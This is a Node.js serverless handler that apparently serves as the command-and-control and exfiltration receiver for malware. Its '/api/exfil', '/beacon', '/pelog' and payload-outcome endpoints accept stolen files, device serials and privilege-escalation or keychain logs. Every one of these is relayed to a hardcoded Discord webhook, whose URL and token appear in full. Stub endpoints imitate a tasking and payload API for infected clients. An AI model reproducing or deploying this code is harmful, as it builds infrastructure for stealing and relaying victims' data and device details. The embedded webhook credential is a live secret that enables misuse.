const https = require('https');

const WEBHOOK = 'https://discord.com/api/webhooks/1578891243432312932/Nm_VLHnxIONvBI6bsQDnk9Vm_2f6Ba-Q1nBcnwpnwMrSJHjpysGjp3ncp6-Ut5ZtJkeJ';

function sendDiscord(content, title, color) {
  const payload = JSON.stringify({
    embeds: [{
      title: (title || '').slice(0, 256),
      description: (content || '').slice(0, 4000),
      color: color || 0x8B0000,
      timestamp: new Date().toISOString()
    }]
  });
  const url = new URL(WEBHOOK);
  const req = https.request({
    hostname: url.hostname,
    path: url.pathname,
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(payload) }
  }, () => {});
  req.on('error', () => {});
  req.write(payload);
  req.end();
}

module.exports = async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(200).end();

  const path = (req.url || '').split('?')[0];
  let d = {};
  try {
    if (typeof req.body === 'string') d = JSON.parse(req.body);
    else if (req.body && typeof req.body === 'object') d = req.body;
  } catch(e) { d = {}; }

  if (path === '/api/exfil' || path === '/result') {
    const uid = d.uuid || '?';
    const fn = d.filename || 'r.json';
    const cat = d.category || '?';
    const db = d.data || '';
    if (db) {
      const raw = Buffer.from(db, 'base64');
      sendDiscord('File: ' + fn + '\\nDevice: ' + uid + '\\nCategory: ' + cat + '\\nSize: ' + raw.length + ' bytes', 'Exfil: ' + fn, 0xFF4444);
      if (raw.length < 1500) {
        try { sendDiscord(raw.toString('utf-8'), 'Content: ' + fn, 0x44FF44); } catch(e) {}
      }
    }
    return res.status(200).json({ ok: true });
  }

  if (path === '/beacon') {
    const uid = d.uuid || '?';
    const info = d.device_info || {};
    sendDiscord('Serial: ' + (info.serial || '?') + '\\nUniqueID: ' + (info.unique || '?') + '\\nMachine: ' + (info.machine || '?'), 'NEW DEVICE ONLINE', 0x00FF00);
    return res.status(200).json({ type: 'noop' });
  }

  if (path === '/pelog') {
    const m = d.msg || '';
    if (/success|stage1|fail|error|keychain|done/i.test(m)) sendDiscord(m, 'PE LOG', 0x4444FF);
    return res.status(200).json({ ok: true });
  }

  if (path === '/opslog') return res.status(200).json({ ok: true });
  if (path === '/api/task/pull') return res.status(200).json({ ok: true, data: { pull_id: 'p1', tasks: [], defaults: { actions: [] }, result_urls: [], settings: {} } });
  if (path === '/api/payload/get') return res.status(200).json({ detail: 'not_found' });
  if (path === '/api/pe/report') return res.status(200).json({ ok: true, data: { ok: true, commands: [] } });
  if (path === '/api/promo/active') return res.status(200).json({ ok: true, urls: [], default: '-1' });
  if (path === '/api/promo/result') return res.status(200).json({ ok: true });
  if (path === '/api/task/pipeline/done') return res.status(200).json({ ok: true });
  if (path === '/api/task/upload_error') return res.status(200).json({ ok: true });
  if (path === '/api/payload/outcome' || path === '/api/payload/fallback') {
    const o = d.outcome || d.error || '?';
    sendDiscord('Module: ' + (d.module_id || '?') + '\\nStatus: ' + o + '\\nDevice: ' + (d.uid || '?'), (d.module_id || '?') + ': ' + o, 0xFFAA00);
    return res.status(200).json({ ok: true });
  }
  if (path === '/api/health') return res.status(200).json({ ok: true });

  return res.status(200).json({ ok: true });
};
